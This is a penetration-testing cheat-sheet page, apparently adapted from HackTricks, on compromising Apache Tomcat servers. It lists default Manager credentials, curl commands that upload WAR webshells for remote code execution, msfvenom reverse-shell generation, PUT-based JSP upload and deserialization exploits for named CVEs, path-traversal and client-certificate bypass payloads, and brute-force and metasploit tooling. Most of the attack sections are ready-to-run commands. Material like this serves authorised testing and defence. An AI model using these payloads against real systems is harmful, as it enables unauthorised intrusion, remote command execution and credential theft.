# Apache Tomcat

`network-services-pentesting/pentesting-web/tomcat/README.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/tomcat/README.md)

> Apache Tomcat servlet container whose Manager app (WAR deploy) yields RCE on weak/default creds, plus a family of path-traversal, writable-DefaultServlet PUT, deserialization and client-cert bypass flaws.

## Fire when you see (fingerprints)
- HTTP on port 8080 (default) or AJP connector on 8009
- /docs/ index page whose title tag reveals the Tomcat version
- Presence of /manager/html, /manager/status, /manager/text, /host-manager
- Default error pages ("HTTP Status 404 – Not Found / Apache Tomcat")
- Basic-auth prompt on /manager/html realm
- JSESSIONID cookie; .jsp / servlet URLs; /examples/ sample apps


## Detection
- curl -s http://host:8080/docs/ | grep Tomcat for version
- Probe /manager/html, /manager/status, /host-manager for existence and auth prompt
- Test default creds admin:admin, tomcat:tomcat, admin:s3cr3t, tomcat:s3cr3t, admin:tomcat, admin:
- Enumerate /examples/* sample scripts (numguess.jsp, snoop.jsp, SessionExample) for info-leak/XSS
- Writable DefaultServlet probe: curl -X PUT --data test http://host:8080/ht_test.txt then GET it back
- Path-traversal probe: /lalala/..;/manager/html and /;param=value/manager/html


## Exploitation
- Manager WAR deploy -> RCE: curl --upload-file shell.war -u tomcat:pass 'http://host:8080/manager/text/deploy?path=/shell'
- msfvenom -p java/jsp_shell_reverse_tcp -f war -o revshell.war then deploy and hit /revshell/
- Manual JSP webshell packed into WAR (jar -cvf webshell.war *) and request /backup/cmd.jsp
- CVE-2017-12615/12617: PUT /x.jsp/ (trailing slash) writes executable x.jsp when DefaultServlet readonly=false
- CVE-2025-24813: partial PUT with Content-Range stages serialized gadget as .<name>.session, then Cookie: JSESSIONID=.<name> triggers deserialization (needs gadget lib on classpath)
- CVE-2007-1860 mod_jk double-encoded traversal: pathTomcat/%252E%252E/manager/html


## Escalation
- Manager access -> WAR deploy -> OS command execution (webshell / reverse shell)
- Path traversal -> reach protected Manager -> creds/deploy -> RCE
- Writable DefaultServlet -> JSP upload -> RCE
- Loot tomcat-users.xml for realm creds/roles -> Manager -> RCE; in-memory servlet-filter shells for persistence


## Bypasses
- Reverse-proxy mapping traversal: /..;/manager/html and matrix-param /;param=value/manager/html to reach protected paths
- Double URL encoding %252E%252E (mod_jk < 1.2.23)
- Client-cert auth bypass: TLS SNI = unprotected vhost + HTTP Host = protected vhost on same connector (curl --resolve public:443:IP -H 'Host: protected')


## Payloads
```
curl --upload-file monshell.war -u 'tomcat:password' "http://localhost:8080/manager/text/deploy?path=/monshell"
curl -X PUT --data 'test' http://target:8080/ht_test.txt
www.vulnerable.com/lalala/..;/manager/html
pathTomcat/%252E%252E/manager/html
curl -k --http1.1 --resolve public.example:443:192.0.2.10 -H 'Host: protected.example' https://public.example/protected-resource
```


## Tools
- msfvenom
- metasploit exploit/multi/http/tomcat_mgr_upload
- auxiliary/scanner/http/tomcat_mgr_login
- auxiliary/scanner/http/tomcat_enum
- hydra (http-get /manager/html)
- tomcatWarDeployer.py
- clusterd.py
- ApacheTomcatScanner


## Notes
- WAR deploy requires manager-gui (HTML) or manager-script (text API) role; manager-status is read-only; admin-gui/admin-script belong to Host Manager
- DefaultServlet readonly defaults true (PUT/DELETE rejected); allowPartialPut defaults true
- CVE-2025-24813 fixed in 9.0.99/10.1.35/11.0.3; a 5xx after the PUT is NOT proof of gadget execution
- find / -name tomcat-users.xml to locate realm file (path varies per install)


## Diagrams to review (not in text)
- `../../../images/image (150).png` — Screenshot of a typical default Tomcat error page used to fingerprint the server; look at the page title/footer branding and version string shown
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (150).png


## Related
- 8009-pentesting-apache-jserv-protocol-ajp (AJP request-attribute abuse / Ghostcat)
- put-method-webdav.md
- java-servlet-filter-memory-shells.md
- JSP getContextPath() resource-URL XSS

